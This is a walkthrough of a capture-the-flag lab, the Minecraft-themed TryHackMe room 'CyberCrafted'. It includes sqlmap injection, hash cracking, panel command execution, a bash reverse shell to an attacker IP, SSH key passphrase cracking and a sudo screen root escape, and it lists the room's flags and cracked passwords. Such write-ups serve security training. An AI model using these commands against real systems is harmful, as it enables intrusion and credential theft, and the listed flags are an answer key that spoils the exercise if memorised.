# TryHackMe — CyberCrafted

> A Minecraft-themed box: SQL injection on the shop vhost leaks the admin panel, the panel hands you RCE, and the box's secrets hide in the Minecraft server directory — a login plugin that logs passwords in plaintext, then a `sudo screen` GTFOBins hop to root.

## Recon

```bash
nmap -sS -T4 -p- --min-rate 1000 -Pn <target-ip>
nmap -sV -sC -p 22,80,25565 <target-ip>
```

```
22/tcp     OpenSSH 7.6p1 Ubuntu
80/tcp     Apache 2.4.29 (redirects to cybercrafted.thm)
25565/tcp  Minecraft 1.7.2
```

**Q: How many ports open? → `3`**
**Q: Service on the highest port? → `minecraft`** (25565)

Vhost fuzzing finds the subdomains:

```bash
ffuf -w /usr/share/seclists/Discovery/DNS/subdomains-top1million-5000.txt \
  -u http://cybercrafted.thm/ -H "Host: FUZZ.cybercrafted.thm" -ac
```

```
admin   200
store   403
www     200
```

**Q: Subdomains (alphabetical) → `admin store www`**

```bash
echo '<target-ip> cybercrafted.thm admin.cybercrafted.thm store.cybercrafted.thm www.cybercrafted.thm' | sudo tee -a /etc/hosts
```

---

## SQL injection — store vhost

`store.*` is 403 at root, but gobuster finds `search.php`:

```bash
gobuster dir -u http://store.cybercrafted.thm -w <wordlist> -x php,txt,html
# -> search.php (200), assets/
```

**Q: Vulnerable page → `search.php`**

It's a POST form (`search` + `submit`), injectable:

```bash
sqlmap -u http://store.cybercrafted.thm/search.php --data 'search=a&submit=submit' -p search --batch -D webapp -T admin --dump
```

```
Database: webapp  /  Table: admin
+----+------------------------------------------+---------------------+
| id | hash                                     | user                |
+----+------------------------------------------+---------------------+
| 1  | 88b949dd5cdfbecb9f2ecbbfa24e5974234e7c01 | xXUltimateCreeperXx |
| 4  | THM{bbe315906038c3a62d9b195001f75008}    | web_flag            |
+----+------------------------------------------+---------------------+
```

**Q: Admin username → `xXUltimateCreeperXx`**
**Q: Web flag → `THM{bbe315906038c3a62d9b195001f75008}`**

Crack the SHA1:

```bash
echo '88b949dd5cdfbecb9f2ecbbfa24e5974234e7c01' > admin.hash
john --format=raw-sha1 --wordlist=rockyou.txt admin.hash   # -> diamond123456789
```

**Admin login: `xXUltimateCreeperXx` : `diamond123456789`**

---

## Foothold — admin panel RCE

`admin.cybercrafted.thm` login (`uname`/`pwd` → `login.php`) lands on `panel.php`, which has a "Run system commands" box:

```bash
curl -s -c c.txt --data 'uname=xXUltimateCreeperXx&pwd=diamond123456789' http://admin.cybercrafted.thm/login.php
curl -s -b c.txt --data-urlencode 'command=id' --data 'submit=' http://admin.cybercrafted.thm/panel.php
# uid=33(www-data)
```

Reverse shell:

```bash
nc -lvnp 4444   # listener
curl -s -b c.txt --data-urlencode "command=bash -c 'bash -i >& /dev/tcp/<vpn-ip>/4444 0>&1'" --data 'submit=' http://admin.cybercrafted.thm/panel.php
```

---

## Lateral movement

`www-data` can read `xxultimatecreeperxx`'s `.ssh` (world-readable dir) — grab the encrypted `id_rsa` and crack its passphrase:

```bash
ssh2john id_rsa > id_rsa.hash
john --wordlist=rockyou.txt id_rsa.hash    # -> creepin2006
ssh -i id_rsa xxultimatecreeperxx@<target-ip>   # passphrase: creepin2006
```

This user is in the **`minecraft` group (25565)**, which can read the server dir `/opt/minecraft`:

```bash
find / -group minecraft 2>/dev/null
cat /opt/minecraft/minecraft_server_flag.txt
```

**Q: Minecraft server flag → `THM{ba93767ae3db9f5b8399680040a0c99e}`**

The server runs a login plugin:

```
/opt/minecraft/cybercrafted/plugins/LoginSystem_v.2.4.jar
```

**Q: Sketchy plugin → `LoginSystem`**

Its `passwords.yml` holds MD5 hashes — but `cybercrafted`'s (`dcbf543…`) isn't in any wordlist (rabbit hole). The real leak is the plugin's **`log.txt`**, which records registration passwords in plaintext:

```bash
cat /opt/minecraft/cybercrafted/plugins/LoginSystem/log.txt
# [..] cybercrafted registered. PW: JavaEdition>Bedrock
```

```bash
su cybercrafted     # JavaEdition>Bedrock
cat ~/user.txt
```

**Q: User flag → `THM{b4aa20aaf08f174473ab0325b24a45ca}`**

---

## Privesc — sudo screen (GTFOBins)

```bash
sudo -l
# (root) /usr/bin/screen -r cybercrafted
```

`screen` reattached as root drops a root shell:

```bash
sudo /usr/bin/screen -r cybercrafted
# then press Ctrl+A , then C  -> new window as root
id        # uid=0(root)
cat /root/root.txt
```

**Q: Root flag → `THM{8bb1eda065ceefb5795a245568350a70}`**

---

## Takeaways

- **Wildcard theme of the box: secrets live in the Minecraft files, not where you expect.** The MD5 hashes in `passwords.yml` are a deliberate dead end (uncrackable); the plaintext password sits one file over in `log.txt`. When a hash won't crack, read the surrounding files before grinding wordlists.
- **A readable `.ssh` directory is game over for a user** — an encrypted key only buys you the time it takes john to crack the passphrase.
- **Group membership = file access.** Being in `minecraft` (gid 25565) is what exposed `/opt/minecraft` and the plugin logs.
- **`sudo screen` is instant root** (GTFOBins). Never allow `screen` via sudo.
- Credential reuse / plaintext logging ran through the whole box: admin SHA1 → panel, plaintext MC password → system user.
